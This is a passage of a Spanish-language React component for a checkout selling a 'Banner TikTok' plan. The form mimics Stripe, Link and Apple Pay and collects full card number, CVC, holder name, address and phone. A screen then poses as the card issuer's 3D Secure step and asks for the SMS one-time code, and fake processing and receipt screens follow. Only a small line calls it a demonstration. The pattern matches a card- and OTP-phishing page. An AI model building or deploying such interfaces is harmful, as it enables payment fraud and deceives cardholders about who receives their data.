      `Fecha: ${new Date().toLocaleString("es")}`,
      `Referencia: ${ref}`,
      `Cuenta: @${username}`,
      `Entrega estimada: ${plan.delivery}`,
      "",
      "Estado: pagado",
      "La verificación final la decide TikTok.",
    ].join("\n");
    const blob = new Blob([lines], { type: "text/plain;charset=utf-8" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `recibo-${ref}.txt`;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 2000);
  };

  const barWidth = [14, 44, 76, 100][stage] ?? 100;
  const phoneMask = phone.replace(/\D/g, "").slice(-4);

  /* ---------- reto 3D Secure del emisor ---------- */
  if (phase === "secure") {
    const scheme =
      picked.brand === "visa" ? "Visa Secure"
      : picked.brand === "mastercard" ? "Mastercard Identity Check"
      : picked.brand === "amex" ? "American Express SafeKey"
      : "Verificación del emisor";

    return (
      <div className="fixed inset-0 z-[85] flex justify-center overflow-y-auto bg-[#eef0f3]">
        <style>{`
          @keyframes ps-rise { from { transform: translateY(16px); opacity: 0 } to { transform: translateY(0); opacity: 1 } }
          @keyframes ps-shake2 { 0%,100% { transform: translateX(0) } 18% { transform: translateX(-5px) } 55% { transform: translateX(5px) } 82% { transform: translateX(-2px) } }
        `}</style>

        <div
          className="w-full max-w-[430px] bg-white shadow-[0_0_70px_rgba(15,23,42,.12)]"
          style={{ animation: "ps-rise .32s cubic-bezier(.22,.61,.36,1) both" }}
        >
          <div className="flex items-center justify-between bg-[#0f2b46] px-4 py-[13px] text-white">
            <span className="flex items-center gap-[7px] text-[13px] font-semibold tracking-[-0.01em]">
              <Lock className="h-[13px] w-[13px]" strokeWidth={2.4} /> {scheme}
            </span>
            <span className="text-[9.5px] font-medium uppercase tracking-[0.16em] text-white/55">Pago seguro</span>
          </div>

          <div className="px-5 pb-6 pt-6">
            <div className="flex items-center gap-3">
              <span className="flex h-11 w-11 shrink-0 items-center justify-center rounded-xl border border-[#e3e6ea] bg-[#f6f7f9] text-[15px] font-bold text-[#0f2b46]">
                {country.flag}
              </span>
              <div className="min-w-0">
                <p className="text-[15px] font-semibold leading-tight text-[#101828]">Banco emisor</p>
                <p className="mt-0.5 text-[12px] text-[#667085]">Autenticación en dos pasos</p>
              </div>
            </div>

            <h2 className="mt-5 text-[19px] font-semibold leading-[1.3] tracking-[-0.02em] text-[#101828]">
              Confirma el código que enviamos por SMS
            </h2>

            <p className="mt-2 text-[13.5px] leading-[1.55] text-[#5b6472]">
              Para autorizar el pago de <span className="font-semibold text-[#101828]">{price}</span> a{" "}
              <span className="font-semibold text-[#101828]">Banner TikTok</span>, introduce el código de 6 dígitos
              enviado al <span className="font-medium text-[#101828]">+{country.dial} •••• {phoneMask || "0000"}</span>.
            </p>

            <div className="mt-4 flex items-center gap-2 rounded-[10px] border border-[#e3e6ea] bg-[#f8f9fb] px-3 py-2.5">
              <CardGlyph />
              <span className="text-[12.5px] text-[#5b6472]">
                {picked.brand ? BRAND_LABEL[picked.brand] : "Tarjeta"} •••• {picked.last4}
              </span>
              <span className="ml-auto text-[12.5px] font-semibold tabular-nums text-[#101828]">{price}</span>
            </div>

            <div
              className="mt-6 flex justify-center gap-[7px]"
              style={otpError ? { animation: "ps-shake2 .32s ease-in-out" } : undefined}
            >
              {otp.map((d, i) => (
                <input
                  key={i}
                  ref={(el) => { otpRefs.current[i] = el; }}
                  value={d}
                  inputMode="numeric"
                  autoComplete="one-time-code"
                  maxLength={1}
                  aria-label={`Dígito ${i + 1}`}
                  onChange={(e) => {
                    const v = e.target.value.replace(/\D/g, "");
                    setOtpError(false);
                    if (!v) {
                      setOtp((p) => p.map((x, j) => (j === i ? "" : x)));
                      return;
                    }
                    setOtp((p) => {
                      const n = [...p];
                      v.split("").forEach((ch, k) => { if (i + k < 6) n[i + k] = ch; });
                      return n;
                    });
                    otpRefs.current[Math.min(i + v.length, 5)]?.focus();
                  }}
                  onKeyDown={(e) => {
                    if (e.key === "Backspace" && !d && i > 0) otpRefs.current[i - 1]?.focus();
                  }}
                  onPaste={(e) => {
                    const v = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6);
                    if (!v) return;
                    e.preventDefault();
                    setOtp(Array.from({ length: 6 }, (_, k) => v[k] ?? ""));
                    otpRefs.current[5]?.focus();
                  }}
                  className={`h-[54px] w-[42px] rounded-[10px] border-[1.5px] text-center text-[22px] font-semibold tabular-nums text-[#0f2b46] outline-none transition-colors ${
                    otpError ? "border-[#df1b41] bg-[#fdf3f5]"
                    : d ? "border-[#0f2b46] bg-[#0f2b46]/[0.045]"
                    : "border-[#d7dbe1] bg-white focus:border-[#0f2b46]"
                  }`}
                />
              ))}
            </div>

            {otpError && (
              <p role="alert" className="mt-3 flex items-center justify-center gap-1.5 text-[12.5px] text-[#df1b41]">
                <AlertCircle className="h-3.5 w-3.5" /> Introduce los 6 dígitos del SMS.
              </p>
            )}

            <button
              type="button"
              onClick={confirm3ds}
              disabled={otp.some((d) => !d)}
              className="mt-6 flex h-[50px] w-full items-center justify-center rounded-[10px] bg-[#0f2b46] text-[16px] font-semibold text-white transition-all duration-150 enabled:hover:bg-[#123a5e] enabled:active:scale-[0.995] disabled:opacity-45"
            >
              Confirmar pago
            </button>

            <div className="mt-3.5 flex items-center justify-center gap-1.5 text-[12.5px] text-[#667085]">
              {resendIn > 0 ? (
                <span>Reenviar código en 00:{String(resendIn).padStart(2, "0")}</span>
              ) : (
                <button type="button" onClick={resend} className="flex items-center gap-1.5 font-medium text-[#0f2b46] underline underline-offset-2">
                  <RotateCcw className="h-3 w-3" /> Reenviar código
                </button>
              )}
            </div>

            <p className="mt-2 text-center text-[10.5px] text-[#a2a3ad]">
              Demostración: cualquier código de 6 dígitos es válido.
            </p>

            <div className="mt-6 flex items-center justify-between border-t border-[#eef0f3] pt-3.5">
              <span className="text-[10.5px] text-[#98a2b3]">Ref {ref}</span>
              <span className="flex items-center gap-1 text-[10.5px] text-[#98a2b3]">
                <Lock className="h-3 w-3" /> Cifrado TLS
              </span>
            </div>
          </div>
        </div>
      </div>
    );
  }

  /* ---------- autorización ---------- */
  if (phase === "processing") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <style>{`
          @keyframes ps-spin { to { transform: rotate(360deg); } }
          @keyframes ps-pop { 0% { transform: scale(.4); opacity: 0 } 60% { transform: scale(1.15); opacity: 1 } 100% { transform: scale(1); opacity: 1 } }
          @keyframes ps-fade { from { opacity: 0; transform: translateY(8px) } to { opacity: 1; transform: translateY(0) } }
          @keyframes ps-pulse { 0% { transform: scale(.85); opacity: .5 } 70% { transform: scale(1.6); opacity: 0 } 100% { opacity: 0 } }
          .ps-in { animation: ps-fade .4s cubic-bezier(.22,.61,.36,1) both; }
        `}</style>

        <div className="relative flex h-[100dvh] w-full max-w-[520px] flex-col items-center justify-center overflow-hidden bg-white px-7 text-center text-[#30313d]">
          <div className="pointer-events-none absolute left-1/2 top-[34%] h-72 w-72 rounded-full bg-[#0570de]/[0.06] blur-3xl" style={{ animation: "ps-pulse 4.5s ease-in-out infinite" }} />

          <div className="relative z-10 flex flex-col items-center">
            <div className="relative flex h-[80px] w-[80px] items-center justify-center">
              <span className="absolute inset-0 rounded-full bg-[#0570de]/10" style={{ animation: "ps-pulse 2s cubic-bezier(.25,.8,.4,1) infinite" }} />
              <span className="absolute inset-0 rounded-full border-[3px] border-[#eef0f4]" />
              <span className="absolute inset-0 rounded-full border-[3px] border-transparent border-t-[#0570de] border-r-[#0570de]/45" style={{ animation: "ps-spin .8s linear infinite" }} />
              <span className="absolute inset-[14px] flex items-center justify-center rounded-full bg-white shadow-[inset_0_0_0_1px_#f1f1f5]">
                <CreditCard className="h-[22px] w-[22px] text-[#0570de]" />
              </span>
            </div>

            <p className="ps-in mt-7 flex items-center gap-2 text-[10.5px] font-semibold uppercase tracking-[0.16em] text-[#9b9ca6]">
              {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4} · {price}
            </p>

            <h2 className="ps-in mt-3 max-w-[310px] text-[24px] font-bold leading-[1.22] tracking-[-0.02em] text-[#30313d]" style={{ animationDelay: "120ms" }}>
              Procesando el pago…
            </h2>

            <p className="ps-in mt-3.5 max-w-[300px] text-[14.5px] leading-relaxed text-[#6d6e78]" style={{ animationDelay: "200ms" }}>
              El banco está autorizando el cargo. No cierres esta pantalla.
            </p>

            <div className="mt-7 w-full max-w-[262px] space-y-2.5">
              {STEPS.map((label, i) => {
                const done = stage > i;
                const active = stage === i;
                return (
                  <div key={label} className="flex items-center gap-2.5 text-left" style={{ opacity: done || active ? 1 : 0.5, transition: "opacity .35s ease" }}>
                    <span className="relative flex h-[18px] w-[18px] shrink-0 items-center justify-center">
                      {done ? (
                        <span className="flex h-[18px] w-[18px] items-center justify-center rounded-full bg-[#0f9d58]" style={{ animation: "ps-pop .38s cubic-bezier(.22,.9,.32,1.4) both" }}>
                          <Check className="h-3 w-3 text-white" strokeWidth={3} />
                        </span>
                      ) : active ? (
                        <span className="h-[14px] w-[14px] rounded-full border-[2px] border-[#0570de]/25 border-t-[#0570de]" style={{ animation: "ps-spin .7s linear infinite" }} />
                      ) : (
                        <span className="h-[7px] w-[7px] rounded-full bg-[#d7d8e0]" />
                      )}
                    </span>
                    <span className={`text-[13px] leading-none ${done || active ? "text-[#30313d]" : "text-[#a2a3ad]"}`}>{label}</span>
                  </div>
                );
              })}
            </div>

            <div className="mt-7 h-[3px] w-[220px] overflow-hidden rounded-full bg-[#f0f0f5]">
              <div className="h-full rounded-full bg-[#0570de]" style={{ width: `${barWidth}%`, transition: "width 1.2s cubic-bezier(.25,.8,.35,1)" }} />
            </div>

            <p className="ps-in mt-6 flex items-center gap-1.5 text-[10.5px] text-[#8d8e98]" style={{ animationDelay: "320ms" }}>
              <Lock className="h-3 w-3" /> Ref {ref} · Conexión cifrada
            </p>
          </div>
        </div>
      </div>
    );
  }

  /* ---------- comprobante ---------- */
  if (phase === "done") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center overflow-y-auto bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <style>{`
          @keyframes ps-draw { to { stroke-dashoffset: 0 } }
          @keyframes ps-halo { from { transform: scale(.62); opacity: .5 } to { transform: scale(1.6); opacity: 0 } }
          @keyframes ps-up { from { opacity: 0; transform: translateY(10px) } to { opacity: 1; transform: translateY(0) } }
          .ps-up { animation: ps-up .45s cubic-bezier(.22,.61,.36,1) both; }
        `}</style>

        <div className="flex min-h-full w-full max-w-[430px] flex-col items-center px-6 pb-[max(26px,env(safe-area-inset-bottom))] pt-[max(52px,env(safe-area-inset-top))] text-center">
          <div className="relative flex h-[88px] w-[88px] items-center justify-center">
            <span className="absolute inset-0 rounded-full bg-[#0f9d58]/20" style={{ animation: "ps-halo 1.5s ease-out .15s both" }} />
            <span className="absolute inset-0 rounded-full bg-[#0f9d58]/20" style={{ animation: "ps-halo 1.5s ease-out .55s both" }} />
            <span className="relative flex h-[68px] w-[68px] items-center justify-center rounded-full bg-[#0f9d58] shadow-[0_12px_26px_rgba(15,157,88,.34)]">
              <svg width="34" height="34" viewBox="0 0 24 24" fill="none" aria-hidden="true">
                <path
                  d="M4.6 12.6 9.4 17.4 19.6 7.2"
                  stroke="#fff" strokeWidth="2.7" strokeLinecap="round" strokeLinejoin="round"
                  strokeDasharray="26" strokeDashoffset="26"
                  style={{ animation: "ps-draw .5s cubic-bezier(.65,0,.35,1) .18s forwards" }}
                />
              </svg>
            </span>
          </div>

          <p className="ps-up mt-6 text-[10.5px] font-semibold uppercase tracking-[0.18em] text-[#8d8e98]" style={{ animationDelay: "80ms" }}>
            Ref {ref}
          </p>
          <h2 className="ps-up mt-2 text-[26px] font-bold leading-tight tracking-[-0.03em] text-[#0f9d58]" style={{ animationDelay: "140ms" }}>
            Pago completado
          </h2>
          <p className="ps-up mt-2 text-[15px] text-[#6d6e78]" style={{ animationDelay: "200ms" }}>
            {price} · Plan {plan.name}
          </p>

          <div className="ps-up mt-6 w-full rounded-[16px] border border-[#e8eaed] bg-[#fafbfc] p-4 text-left" style={{ animationDelay: "260ms" }}>
            <div className="flex items-center justify-between border-b border-dashed border-[#e0e3e7] pb-3">
              <div className="flex items-center gap-2">
                <TikTokGlyph size={26} />
                <span className="text-[13.5px] font-semibold text-[#101828]">Banner TikTok</span>
              </div>
              <span className="rounded-full bg-[#e9f7ee] px-2 py-[3px] text-[9.5px] font-bold uppercase tracking-[0.1em] text-[#0f7b45]">Pagado</span>
            </div>

            <dl className="mt-3 space-y-[9px] text-[12.5px]">
              <div className="flex items-center justify-between gap-3">
                <dt className="text-[#6d6e78]">Concepto</dt>
                <dd className="text-right font-medium text-[#101828]">Plan {plan.name}</dd>
              </div>
              <div className="flex items-center justify-between gap-3">
                <dt className="text-[#6d6e78]">Importe</dt>
                <dd className="text-right font-semibold tabular-nums text-[#101828]">{price}</dd>
              </div>
              <div className="flex items-center justify-between gap-3">
                <dt className="text-[#6d6e78]">Método</dt>
                <dd className="flex items-center gap-1.5 font-medium text-[#101828]">
                  {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4}
                </dd>
              </div>
              <div className="flex items-center justify-between gap-3">
                <dt className="text-[#6d6e78]">Fecha</dt>
                <dd className="text-right font-medium text-[#101828]">{new Date().toLocaleDateString("es")}</dd>
              </div>
              <div className="flex items-center justify-between gap-3">
                <dt className="text-[#6d6e78]">Cuenta</dt>
                <dd className="truncate text-right font-medium text-[#101828]">@{username}</dd>
              </div>
            </dl>

            <div className="mt-3 border-t border-dashed border-[#e0e3e7] pt-3">
              <p className="flex items-start gap-1.5 text-[11.5px] leading-snug text-[#6d6e78]">
                <Clock className="mt-[1px] h-3.5 w-3.5 shrink-0 text-[#0f7b45]" />
                Tu solicitud entra en revisión. Entrega estimada en {plan.delivery}.
              </p>
            </div>
          </div>

          <p className="ps-up mt-3 text-[11.5px] leading-relaxed text-[#8d8e98]" style={{ animationDelay: "320ms" }}>
            {sendOk === false
              ? `Sin confirmación del servidor. Guarda la referencia ${ref} y escríbenos.`
              : "Comprobante guardado. Puedes descargarlo o volver cuando quieras."}
          </p>

          <button
            type="button"
            onClick={downloadReceipt}
            className="mt-5 flex h-[50px] w-full items-center justify-center gap-2 rounded-full bg-[#0a84ff] text-[16px] font-semibold text-white transition-all duration-150 hover:bg-[#2b95ff] active:scale-[0.99]"
          >
            <CreditCard className="h-4 w-4" strokeWidth={2} /> Descargar comprobante
          </button>
          <button
            type="button"
            onClick={onClose}
            className="mt-2.5 h-[50px] w-full rounded-full border border-[#e3e6ea] bg-white text-[15px] font-medium text-[#30313d] transition-colors hover:bg-[#f6f7f9]"
          >
            Listo
          </button>

          <p className="mt-4 flex items-center gap-1.5 text-[10.5px] text-[#a2a3ad]">
            <Lock className="h-3 w-3" /> Operación cifrada · No hay renovación automática
          </p>
        </div>
      </div>
    );
  }

  /* ---------- formulario ---------- */
  return (
    <div className="fixed inset-0 z-[80] overflow-y-auto overscroll-contain bg-white" style={{ WebkitOverflowScrolling: "touch" }}>
      <style>{`
        @keyframes ps-shake { 0%,100% { transform: translateX(0) } 25% { transform: translateX(-4px) } 75% { transform: translateX(4px) } }
        @keyframes ps-sheet { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ps-veil { from { opacity: 0 } to { opacity: 1 } }
        .ps-sheet { animation: ps-sheet .34s cubic-bezier(.32,.72,0,1) both; }
        .ps-veil { animation: ps-veil .22s ease-out both; }
      `}</style>

      <div className="min-h-full bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <form onSubmit={startPay} noValidate className="mx-auto w-full max-w-[414px] bg-white pb-10 text-[#1a1a1a] antialiased">
          <div className="bg-[#1f1f1f] px-[17px] pb-[11px] pt-[max(6px,env(safe-area-inset-top))] text-center text-white">
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-[9px]">
                <button type="button" onClick={onClose} aria-label="Volver"
                  className="-ml-[9px] flex h-[34px] w-[34px] items-center justify-center rounded-full text-white/85 transition-colors hover:bg-white/10 active:bg-white/15">
                  <ChevronLeft className="h-[22px] w-[22px]" strokeWidth={2.2} />
                </button>
                <HeartLogo />
              </div>
              <button type="button" onClick={() => setLegal("details")} className="flex items-center gap-[6px] text-[15px] text-white/90 transition-opacity hover:opacity-80">
                <span className="underline decoration-white/70 decoration-dotted decoration-[1.3px] underline-offset-[5px]">Detalles</span>
                <ChevronDown className="h-[18px] w-[18px]" strokeWidth={2.4} />
              </button>
            </div>

            <p className="mt-[26px] text-[16.5px] leading-none text-[#a3a3a3]">Plan {plan.name} · Banner TikTok</p>

            <p className="mt-[7px] flex items-baseline justify-center gap-[8px]">
              <span className="text-[32px] font-bold leading-none tracking-[-0.03em] text-white tabular-nums">{price}</span>
              <span className="text-[15px] font-medium text-[#a3a3a3]">pago único</span>
            </p>

            <p className="mt-[40px] text-[15px] leading-snug text-[#a3a3a3]">{plan.tagline}</p>

            <button type="button" onClick={() => setLegal("details")}
              className="mt-[12px] inline-flex h-[37px] items-center justify-center gap-[8px] rounded-[8px] bg-[#333333] px-[17px] text-[15px] font-normal text-white transition-colors hover:bg-[#3d3d3d] active:bg-[#464646]">
              Agregar código <ChevronDown className="h-[17px] w-[17px]" strokeWidth={2.2} />
            </button>

            <div className="mt-[16px] grid grid-cols-2 gap-[9px]">
              {currencyOptions.map((cur) => {
                const on = currency === cur;
                return (
                  <button key={cur} type="button" onClick={() => setCurrency(cur)} aria-pressed={on}
                    className={`flex h-[47px] items-center justify-center gap-[10px] rounded-[8px] text-[18px] font-normal text-white transition-all duration-150 ${
                      on ? "border-[1.5px] border-white bg-[#2b2b2b]" : "border-[1.5px] border-transparent bg-[#333333] hover:bg-[#3b3b3b]"
                    }`}>
                    <span className="text-[19px] leading-none">{cur === "USD" ? "🇺🇸" : country.flag}</span>
                    {cur}
                  </button>
                );
              })}
            </div>

            <p className="mx-auto mt-[11px] max-w-[360px] text-[14.5px] leading-[1.5] text-[#9a9a9a]">
              {country.currency === "USD"
                ? "El cargo se hará en dólares estadounidenses."
                : `1 USD ≈ ${country.rate.toLocaleString("es")} ${country.currency}. Los cargos pueden variar según los tipos de cambio.`}
            </p>

            <div className="mt-[19px] flex items-center justify-between gap-3 rounded-[10px] bg-[#2b2b2b] px-[15px] py-[13px] text-left">
              <div className="flex items-center gap-[12px]">
                <Clock className="h-[15px] w-[15px] shrink-0 text-[#b9e8a3]" strokeWidth={2.2} />
                <p className="text-[15px] leading-[1.35] text-white">Entrega en {plan.delivery}</p>
              </div>
            </div>
          </div>

          <div className="bg-white px-[17px] pt-[26px]">
            <div className="grid grid-cols-2 gap-[9px]">
              <button type="button" onClick={openApple} className="flex h-[68px] items-center justify-center rounded-[8px] bg-black text-white transition-transform active:scale-[0.99]" aria-label="Apple Pay">
                <AppleGlyph size={24} />
                <span className="ml-[2px] mt-[1px] text-[28px] font-medium leading-none tracking-[-0.025em]">Pay</span>
              </button>
              <button type="button" onClick={() => startPay()} className="flex h-[68px] items-center justify-center rounded-[8px] bg-[#6cdc8c] transition-transform active:scale-[0.99]" aria-label="Link">
                <LinkGlyph />
              </button>
            </div>

            <div className="mt-[28px] flex items-center gap-[14px]">
              <span className="h-px flex-1 bg-[#e3e3e3]" />
              <span className="text-[14px] font-normal uppercase tracking-[0.085em] text-[#8a8a8a]">O bien</span>
              <span className="h-px flex-1 bg-[#e3e3e3]" />
            </div>

            <h2 className="mt-[18px] text-[18px] font-bold tracking-[-0.015em] text-[#1a1a1a]">Método de pago</h2>

            <div className="mt-[12px] rounded-[12px] border border-[#e5e5e5] p-[16px] pb-0">
              <div className="flex items-center gap-[14px] pb-[13px]">
                <span className="flex h-[15px] w-[15px] shrink-0 items-center justify-center rounded-full border-[5.5px] border-[#111] bg-white" aria-hidden="true" />
                <CardGlyph />
                <span className="text-[16px] text-[#1a1a1a]">Tarjeta</span>
              </div>

              <p className="mb-[6px] text-[15px] text-[#4a4a4a]">Información de la tarjeta</p>

              <div id="ps-card" className={`overflow-hidden rounded-[12px] border bg-white transition-colors focus-within:border-[#a8a8a8] ${field === "card" || field === "exp" || field === "cvc" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`}>
                <div className="flex h-[42px] items-center gap-2 pl-[13px] pr-[8px]">
                  <input id="ps-number" type="text" placeholder="1234 1234 1234 1234" value={card}
                    onChange={(e) => setCard(formatCardBranded(e.target.value))}
                    autoComplete="cc-number" inputMode="numeric" autoCapitalize="off" spellCheck={false} maxLength={25}
                    aria-invalid={field === "card"}
                    className="h-full min-w-0 flex-1 bg-transparent text-[16px] tracking-[0.01em] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                  <div className="flex shrink-0 items-center gap-[4.5px]">
                    {brand ? <Logo brand={brand} /> : (["visa", "mastercard", "amex", "jcb"] as const).map((b) => <Logo key={b} brand={b} />)}
                  </div>
                </div>

                <div className="grid grid-cols-2 border-t border-[#e5e5e5]">
                  <div id="ps-exp" className="flex h-[42px] items-center border-r border-[#e5e5e5]">
                    <input id="ps-exp-input" type="text" placeholder="MM/AA" value={expiry}
                      onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                      autoComplete="cc-exp" inputMode="numeric" maxLength={5}
                      aria-invalid={field === "exp"}
                      className="h-full w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                  </div>
                  <div id="ps-cvc" className="flex h-[42px] items-center gap-2 pl-[13px] pr-[9px]">
                    <input id="ps-cvc-input" type="text" placeholder="CVC" value={cvc}
                      onChange={(e) => setCvc(onlyDigits(e.target.value, cvvMax))}
                      autoComplete="cc-csc" inputMode="numeric" maxLength={cvvMax}
                      aria-invalid={field === "cvc"}
                      className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                    <CvcGlyph />
                  </div>
                </div>
              </div>

              <p className="mb-[6px] mt-[21px] text-[15px] text-[#1a1a1a]">Nombre del titular de tarjeta</p>
              <div id="ps-holder">
                <input id="ps-name" type="text" placeholder="Nombre completo" value={holder}
                  onChange={(e) => setHolder(e.target.value.toUpperCase())}
                  autoComplete="cc-name" autoCapitalize="characters" spellCheck={false} maxLength={40}
                  aria-invalid={field === "holder"}
                  className={`h-[42px] w-full rounded-[12px] border bg-white px-[13px] text-[16px] uppercase text-[#1a1a1a] outline-none transition-colors placeholder:normal-case placeholder:text-[#9b9b9b] focus:border-[#a8a8a8] ${field === "holder" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`} />
              </div>

              <p className="mb-[6px] mt-[23px] text-[15px] text-[#1a1a1a]">Dirección de facturación</p>

              <div id="ps-address" className={`overflow-hidden rounded-[12px] border bg-white ${field === "address" || field === "zip" ? "border-[#df1b41]" : "border-[#e5e5e5]"}`}>
                <div className="relative">
                  <select id="ps-country" value={country.code}
                    onChange={(e) => {
                      const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
                      setCountry(c);
                      setCurrency(c.currency);
                    }}
                    className="h-[44px] w-full cursor-pointer appearance-none bg-white pl-[13px] pr-[42px] text-[16px] text-[#1a1a1a] outline-none">
                    {COUNTRIES.map((c) => <option key={c.code} value={c.code}>{c.flag} {c.name}</option>)}
                  </select>
                  <ChevronDown className="pointer-events-none absolute right-[12px] top-1/2 h-[20px] w-[20px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
                </div>

                <div className="border-t border-[#e5e5e5]">
                  <input id="ps-address-input" type="text" placeholder="Línea 1 de dirección" value={address}
                    onChange={(e) => setAddress(e.target.value)}
                    autoComplete="street-address" maxLength={80} aria-invalid={field === "address"}
                    className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                </div>

                <div className="flex h-[44px] items-center gap-3 border-t border-[#e5e5e5] pl-[13px] pr-[9px]">
                  <input id="ps-address2" type="text" placeholder="Línea 2 de dirección" value={address2}
                    onChange={(e) => setAddress2(e.target.value)}
                    autoComplete="address-line2" maxLength={80}
                    className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                  <span className="shrink-0 rounded-[6px] border border-[#dcdcdc] px-[8px] py-[5px] text-[14px] leading-none text-[#8a8a8a]">Opcional</span>
                </div>

                <div className="border-t border-[#e5e5e5]">
                  <input id="ps-city" type="text" placeholder="Ciudad" value={city}
                    onChange={(e) => setCity(e.target.value)}
                    autoComplete="address-level2" maxLength={60}
                    className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                </div>

                <div id="ps-zip" className="border-t border-[#e5e5e5]">
                  <input id="ps-zip-input" type="text" placeholder="Código postal" value={zip}
                    onChange={(e) => setZip(e.target.value.toUpperCase())}
                    autoComplete="postal-code" inputMode="numeric" maxLength={10} aria-invalid={field === "zip"}
                    className="h-[44px] w-full bg-transparent px-[13px] text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                </div>
              </div>

              <label className="mt-[18px] flex cursor-pointer items-start gap-[12px]">
                <span className="relative mt-[2px] flex h-[19px] w-[19px] shrink-0 items-center justify-center">
                  <input type="checkbox" checked={save} onChange={(e) => setSave(e.target.checked)}
                    className="peer h-[19px] w-[19px] cursor-pointer appearance-none rounded-[4px] border border-[#c9c9c9] bg-white transition-colors checked:border-[#111] checked:bg-[#111]" />
                  <Check className="pointer-events-none absolute h-3 w-3 text-white opacity-0 peer-checked:opacity-100" strokeWidth={3.4} />
                </span>
                <span className="text-[16px] leading-[1.42] text-[#1a1a1a]">
                  Guardar mi información de pago para futuras compras
                </span>
              </label>

              <div className="-mx-[16px] mt-[16px] flex items-center gap-[14px] border-t border-[#e5e5e5] px-[16px] pb-[14px] pt-[18px]">
                <span className="flex h-[15px] w-[15px] shrink-0 items-center justify-center rounded-full border-[1.5px] border-[#c9c9c9] bg-white" aria-hidden="true" />
                <span className="flex items-center gap-[9px] text-[16px] text-[#1a1a1a]">
                  <span className="flex h-[17px] items-center rounded-[3px] border border-[#111] bg-white px-[4px]">
                    <AppleGlyph size={11} />
                    <span className="ml-[1px] text-[11px] font-medium leading-none tracking-[-0.03em]">Pay</span>
                  </span>
                  Apple Pay
                </span>
              </div>
            </div>

            {error && (
              <p role="alert" style={{ animation: "ps-shake .3s ease-in-out" }}
                className="mt-3 flex items-start gap-1.5 text-[13px] leading-snug text-[#df1b41]">
                <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {error}
              </p>
            )}

            <div className="mt-[20px] overflow-hidden rounded-[10px] border border-[#e5e5e5]">
              <div className="px-[13px] pb-[13px] pt-[13px]">
                <p className="mb-[6px] text-[14.5px] text-[#1a1a1a]">Número de teléfono</p>
                <div className="flex h-[44px] items-center gap-[9px] rounded-[9px] border border-[#e5e5e5] pl-[10px] pr-[9px]">
                  <span className="flex shrink-0 items-center gap-[5px] text-[14px] text-[#1a1a1a]">
                    <span className="text-[17px] leading-none">{country.flag}</span>
                    <span className="tabular-nums text-[#6b6b6b]">+{country.dial}</span>
                  </span>
                  <input id="ps-phone" type="tel" placeholder={country.placeholder} value={phone}
                    onChange={(e) => setPhone(e.target.value.replace(/[^\d\s-]/g, "").slice(0, 15))}
                    autoComplete="tel" inputMode="tel"
                    className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#1a1a1a] outline-none placeholder:text-[#9b9b9b]" />
                  <span className="shrink-0 rounded-[6px] border border-[#dcdcdc] px-[8px] py-[5px] text-[14px] leading-none text-[#8a8a8a]">Opcional</span>
                </div>
              </div>
              <p className="border-t border-[#e5e5e5] px-[13px] py-[13px] text-[14.5px] leading-[1.55] text-[#4a4a4a]">
                Al proporcionar mi número de teléfono, acepto crear una cuenta y guardar mi información de pago en Link, sujeto a las{" "}
                <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#1a1a1a]/60 underline-offset-[3px]">Condiciones</button> y la{" "}
                <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#1a1a1a]/60 underline-offset-[3px]">Política de privacidad</button>.
              </p>
            </div>

            <p className="mt-[24px] px-[11px] text-center text-[15.5px] leading-[1.55] text-[#4a4a4a]">
              Al confirmar, autorizas a Banner TikTok a cobrar {price} por el plan {plan.name} en {currency} a la tasa de cambio indicada o a la vigente en el momento de la facturación.
            </p>

            <button type="submit"
              className="mt-[22px] flex h-[54px] w-full items-center justify-center rounded-[8px] bg-[#5b4ce0] text-[18px] font-medium text-white transition-all duration-150 hover:bg-[#4f42d0] active:scale-[0.995]">
              Pagar {price}
            </button>

            <p className="mt-[24px] flex items-center justify-center gap-[16px] text-[16px] text-[#4a4a4a]">
              <span className="flex items-center gap-[6px]">
                Powered by <span className="text-[18px] font-bold tracking-[-0.05em] text-[#1a1a1a]">stripe</span>
              </span>
              <span className="h-[21px] w-px bg-[#d5d5d5]" />
              <button type="button" onClick={() => setLegal("terms")}>Condiciones</button>
              <button type="button" onClick={() => setLegal("privacy")}>Privacidad</button>
            </p>
          </div>
        </form>
      </div>

      {/* ---------- hojas legales ---------- */}
      {legal && (
        <div className="fixed inset-0 z-[90] flex items-end justify-center">
          <div className="ps-veil absolute inset-0 bg-black/55" onClick={() => setLegal(null)} />
          <div className="ps-sheet relative flex max-h-[86dvh] w-full max-w-[430px] flex-col overflow-hidden rounded-t-[18px] bg-white pb-[env(safe-area-inset-bottom)]">
            <div className="flex items-center justify-between border-b border-[#ececec] px-4 py-3">
              <h2 className="text-[17px] font-semibold text-[#1a1a1a]">
